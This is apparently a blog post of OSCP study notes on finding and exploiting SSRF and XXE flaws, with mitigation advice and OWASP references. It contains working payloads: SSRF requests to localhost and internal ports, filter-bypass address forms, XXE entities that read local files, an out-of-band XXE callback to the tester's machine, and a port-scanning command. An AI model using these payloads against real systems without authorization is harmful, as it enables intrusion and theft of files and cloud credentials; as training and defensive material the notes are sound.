---
lang: en
title: "SSRF and XXE: making the server ask for you"
date: 2026-12-27 13:10:00 +0100
categories: [OSCP Notes, Web]
tags: [oscp, web, ssrf, xxe]
description: "Two flaws with the same result: a request sent from the inside. How to confirm them, what to reach, and how to block them."
---

## When to use this

- **SSRF**: when a parameter contains an address, or when the server fetches something: link preview, import, webhook, PDF generation.
- **XXE**: when the application reads XML, including where it is hidden: SOAP, SVG images, Office documents.

## Quick commands

SSRF: first toward your machine, then toward the server itself.

```bash
python3 -m http.server 8000
curl -s --data-urlencode 'url=http://10.10.14.5:8000/test' http://10.10.10.10/preview
curl -s --data-urlencode 'url=http://127.0.0.1:8080/' http://10.10.10.10/preview
```

XXE: first a harmless entity.

```xml
<?xml version="1.0"?>
<!DOCTYPE order [ <!ENTITY test "it-works"> ]>
<order><name>&test;</name></order>
```

If `it-works` appears in the response, entities are resolved. Then a file:

```xml
<?xml version="1.0"?>
<!DOCTYPE order [ <!ENTITY file SYSTEM "file:///etc/hostname"> ]>
<order><name>&file;</name></order>
```

## How it works

In both cases, the request comes from the server. It crosses the firewall from the inside, and reaches services that trust the local network.

### SSRF: what to reach

| Target | Interest |
|---|---|
| `127.0.0.1` on other ports | administration interfaces without a password |
| internal addresses | machines invisible from outside |
| `169.254.169.254` | cloud metadata, sometimes [temporary keys](/posts/aws-metadata-and-temporary-keys/) |
| `file:///` | local files, if the library accepts it |

Scan the local ports, filtering on the message of a closed port:

```bash
ffuf -w <(seq 1 10000) -u http://10.10.10.10/preview -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'url=http://127.0.0.1:FUZZ/' -fr 'Connection refused'
```

On AWS, version 2 of the metadata service requires a header and a prior request, which a simple SSRF cannot do.

### SSRF: when the address is refused

| Check | What to test |
|---|---|
| forbids `127.0.0.1` | `127.1`, `[::1]`, `2130706433`, a name that resolves to 127.0.0.1 |
| requires a domain at the beginning | `http://allowed.local@127.0.0.1/` |
| checks only the first address | a redirect from your server to the internal address |

The last line is the most common: the application checks what you give, then follows a redirect without checking again.

### XXE: when nothing is displayed

Declare a parameter entity that contacts your machine:

```xml
<?xml version="1.0"?>
<!DOCTYPE order [ <!ENTITY % out SYSTEM "http://10.10.14.5:8000/xxe"> %out; ]>
<order><name>test</name></order>
```

A request received proves the flaw. The rest, such as sending a file through an external DTD, depends on the parser and the content of the file.

PHP has a useful filter to read source code without breaking the XML: `php://filter/convert.base64-encode/resource=index.php`.

## Common mistakes

- **Concluding from an error message.** "Invalid address" may come after the request. Watch your server.
- **Reading `/etc/passwd` when a value has a limited length.** Start with a short file, `/etc/hostname`.
- **A file with `<` or `&` in XXE.** It breaks the XML. Encode it with the PHP filter.
- **Forgetting JSON.** Some APIs also accept XML if you change `Content-Type`.
- **Testing the entity bomb ("billion laughs").** It is a denial of service. Do not do it without agreement.

## Detection and mitigation

- SSRF: a list of allowed destinations, resolve the name then check **the address actually used**, refuse redirects, and only accept `http` and `https`.
- Filter outgoing traffic from the application server. This is the only measure that still works when the code is wrong.
- In the cloud, require version 2 of the metadata service.
- XXE: disable DTDs and external entities in the parser. Recent libraries often do this by default: check yours.
- Alert on requests from a web server to `169.254.169.254` or to unusual internal ports.

## References

- [OWASP: SSRF Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [OWASP: XXE Prevention](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
- [PortSwigger: SSRF](https://portswigger.net/web-security/ssrf) and [XXE](https://portswigger.net/web-security/xxe)
